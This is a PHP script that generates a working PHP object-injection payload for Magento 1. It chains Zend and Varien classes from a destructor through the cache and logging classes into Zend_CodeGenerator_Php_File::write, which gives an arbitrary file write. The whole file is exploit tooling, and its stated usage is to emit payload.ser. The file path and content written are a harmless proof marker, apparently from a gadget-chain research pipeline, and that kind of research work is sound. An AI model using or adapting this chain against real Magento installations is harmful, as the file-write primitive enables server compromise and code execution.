<?php
/**
 * PHP deserialization-chain payload generator
 * project: magento1  chain: fw-1
 * chain: Zend_Memory_Manager::__destruct → Varien_Cache_Backend_Eaccelerator::clean(matchingTag)` → `Zend_Cache_Backend::_log()` → `Zend_Log::log()` → writer `write() → Zend_CodeGenerator_Php_File::write()` → `file_put_contents($this->_filename, $this->generate())
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fw-1.php > payload.ser
 */

namespace {
#[\AllowDynamicProperties]
class Zend_Memory_Manager {
    public $_backend;
    public $_memoryLimit;
    public $_minSize;
    public $_memorySize;
    public $_nextId;
    public $_unloadCandidates;
    public $_sizes;
    public $_lastModified;
    public $_managerId;
    public $_tags;
}

#[\AllowDynamicProperties]
class Varien_Cache_Backend_Eaccelerator {
    public $_directives;
    public $_options;
}

#[\AllowDynamicProperties]
class Zend_Log {
    public $_priorities;
    public $_writers;
    public $_filters;
    public $_extras;
    public $_defaultWriterNamespace;
    public $_defaultFilterNamespace;
    public $_defaultFormatterNamespace;
    public $_origErrorHandler;
    public $_registeredErrorHandler;
    public $_errorHandlerMap;
    public $_timestampFormat;
}

#[\AllowDynamicProperties]
class Zend_CodeGenerator_Php_File {
    public $_filename;
    public $_docblock;
    public $_requiredFiles;
    public $_classes;
    public $_body;
    public $_isSourceDirty;
    public $_indentation;
    public $_sourceContent;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Zend_Memory_Manager'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00Zend_Memory_Manager\x00_backend", "\x00Zend_Memory_Manager\x00_memoryLimit", "\x00Zend_Memory_Manager\x00_minSize", "\x00Zend_Memory_Manager\x00_memorySize", "\x00Zend_Memory_Manager\x00_nextId", "\x00Zend_Memory_Manager\x00_unloadCandidates", "\x00Zend_Memory_Manager\x00_sizes", "\x00Zend_Memory_Manager\x00_lastModified", "\x00Zend_Memory_Manager\x00_managerId", "\x00Zend_Memory_Manager\x00_tags"];
$v2 = (new \ReflectionClass('Varien_Cache_Backend_Eaccelerator'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00*\x00_directives", "\x00*\x00_options"];
$v5 = (new \ReflectionClass('Zend_Log'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00*\x00_priorities", "\x00*\x00_writers", "\x00*\x00_filters", "\x00*\x00_extras", "\x00*\x00_defaultWriterNamespace", "\x00*\x00_defaultFilterNamespace", "\x00*\x00_defaultFormatterNamespace", "\x00*\x00_origErrorHandler", "\x00*\x00_registeredErrorHandler", "\x00*\x00_errorHandlerMap", "\x00*\x00_timestampFormat"];
setp($v5, "_priorities", [3 => 1, 4 => 1, 5 => 1]);
$v11 = (new \ReflectionClass('Zend_CodeGenerator_Php_File'))->newInstanceWithoutConstructor();
$v11->__props = ["\x00*\x00_filename", "\x00*\x00_docblock", "\x00*\x00_requiredFiles", "\x00*\x00_classes", "\x00*\x00_body", "\x00*\x00_isSourceDirty", "\x00*\x00_indentation", "\x00*\x00_sourceContent"];
setp($v11, "_filename", "/data/phpggc-hunt/projects/magento1/exh/proof/fw-1.out");
setp($v11, "_docblock", null);
setp($v11, "_requiredFiles", []);
setp($v11, "_classes", []);
setp($v11, "_body", null);
setp($v11, "_isSourceDirty", false);
setp($v11, "_indentation", "    ");
setp($v11, "_sourceContent", "FW1_MARK\x0A");
setp($v5, "_writers", [0 => $v11]);
setp($v5, "_filters", []);
setp($v5, "_extras", []);
setp($v5, "_defaultWriterNamespace", "Zend_Log_Writer");
setp($v5, "_defaultFilterNamespace", "Zend_Log_Filter");
setp($v5, "_defaultFormatterNamespace", "Zend_Log_Formatter");
setp($v5, "_origErrorHandler", null);
setp($v5, "_registeredErrorHandler", false);
setp($v5, "_errorHandlerMap", false);
setp($v5, "_timestampFormat", "Y-m-d");
setp($v2, "_directives", ["logging" => true, "logger" => $v5]);
setp($v2, "_options", []);
setp($v1, "_backend", $v2);
setp($v1, "_memoryLimit", -1);
setp($v1, "_minSize", 16384);
setp($v1, "_memorySize", 0);
setp($v1, "_nextId", 0);
setp($v1, "_unloadCandidates", []);
setp($v1, "_sizes", []);
setp($v1, "_lastModified", null);
setp($v1, "_managerId", null);
setp($v1, "_tags", [0 => "exh"]);

echo hunt_ws($v1);
}
